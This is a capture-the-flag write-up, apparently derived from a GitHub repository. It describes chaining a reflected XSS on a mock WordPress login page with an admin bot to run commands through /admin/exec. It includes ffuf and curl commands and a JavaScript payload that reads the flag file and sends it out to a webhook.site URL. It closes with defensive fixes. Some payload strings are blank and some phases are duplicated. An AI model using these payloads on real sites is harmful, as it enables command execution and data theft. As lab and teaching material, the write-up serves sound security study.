# XSS2Shell — Abyssinia Blog

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7F631A32767E63AC`
> Repository: Nate-br/ethiopian-ctf-writeups
> Original path: BunaByte/web/XSS2Shell — Abyssinia Blog.md
> Source: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/web/XSS2Shell%20—%20Abyssinia%20Blog.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** BunaByte
**Difficulty:** 

## Description

The site looks like WordPress. The question says: chain a pre-auth reflected XSS on the login page with the admin bot to reach RCE and take the flag. So the goal is not just to pop an alert. The goal is to run a command on the server as the admin.

## Concept

Two small mistakes chained: 1. Reflected XSS: user input goes into the HTML without escaping. 2. A dangerous admin action is protected by a cookie that JavaScript can read, on the same origin as the XSS. So the XSS becomes the admin. Fix: escape the login error output. Use httpOnly cookies. Never run shell commands from an HTTP handler. Put the admin action behind a form with CSRF protection and re-authentication.

## Objective

Reproduce the documented solution for XSS2Shell — Abyssinia Blog and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Look at the login page
- 2. Find the admin endpoint
- 2. Find the admin endpoint (command 2)
- 4. Do it the intended way (through the bot, not with the cookie)

## Tools

ffuf, curl

## Phases

### analysis: 1. Look at the login page

Open GET /wp-login.php?log=TEST. The word TEST comes back inside the error banner, unescaped. So log is the injection point. Try a small payload: The script runs in the page. No login needed. This is the pre-auth reflected XSS.

```bash
/wp-login.php?log=
```

### analysis: 2. Find the admin endpoint

The site has very few routes: /, /wp-login.php, POST /submit-review, /drop, /config/.env, /style.css. A normal wordlist sweep found nothing new. The reason: the hidden route answers 403 without the cookie, so a sweep that filters on 404 sees nothing useful. Run the same sweep with the admin cookie and keep all status codes: Hit: /admin/exec. No cookie: 403 {"error":"forbidden — admin only"} With cookie, no cmd: 400 {"error":"missing ?cmd= parameter"} With cookie and cmd: command output. That is

```bash
ffuf -u https://LAB/FUZZ -w words.txt \
     -H 'Cookie: token=<REDACTED_SECRET>' \
     -mc all -fc 404
```

**Expected:** output.

### analysis: 2. Find the admin endpoint (command 2)

The site has very few routes: /, /wp-login.php, POST /submit-review, /drop, /config/.env, /style.css. A normal wordlist sweep found nothing new. The reason: the hidden route answers 403 without the cookie, so a sweep that filters on 404 sees nothing useful. Run the same sweep with the admin cookie and keep all status codes: Hit: /admin/exec. No cookie: 403 {"error":"forbidden — admin only"} With cookie, no cmd: 400 {"error":"missing ?cmd= parameter"} With cookie and cmd: command output. That is

```bash
curl -H 'Cookie: token=<REDACTED_SECRET>' \
       'https://LAB/admin/exec?cmd=id'
uid=1000(node) gid=1000(node) groups=1000(node)
```

**Expected:** output.

### analysis: 4. Do it the intended way (through the bot, not with the cookie)

Submit a login link that carries the payload. The bot opens it with the admin cookie set, the script calls /admin/exec on the same origin, and sends the output to a webhook. Script that runs in the admin's browser: Submit it: Result: the webhook got [REDACTED] from {target_ip} — the lab server's own address, so the flag came from the bot's browser session, not from us.

```javascript
fetch('/admin/exec?cmd=' + encodeURIComponent('cat /app/flag.txt'))
  .then(r => r.text())
  .then(t => { new Image().src = 'https://webhook.site/TOKEN/?f=' + encodeURIComponent(t); });
```

**Expected:** output to a webhook.

### analysis: 4. Do it the intended way (through the bot, not with the cookie) (command 2)

Submit a login link that carries the payload. The bot opens it with the admin cookie set, the script calls /admin/exec on the same origin, and sends the output to a webhook. Script that runs in the admin's browser: Submit it: Result: the webhook got [REDACTED] from {target_ip} — the lab server's own address, so the flag came from the bot's browser session, not from us.

Documented artifact:
POST /submit-review
url=http://localhost:1337/wp-login.php?log=

**Expected:** output to a webhook.

## Source

- Repository: `Nate-br/ethiopian-ctf-writeups`
- Path: `BunaByte/web/XSS2Shell — Abyssinia Blog.md`
- Commit: `d4d7fb1eb4726f6088db6b8db57db8802e6d1712`
- URL: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/web/XSS2Shell%20—%20Abyssinia%20Blog.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
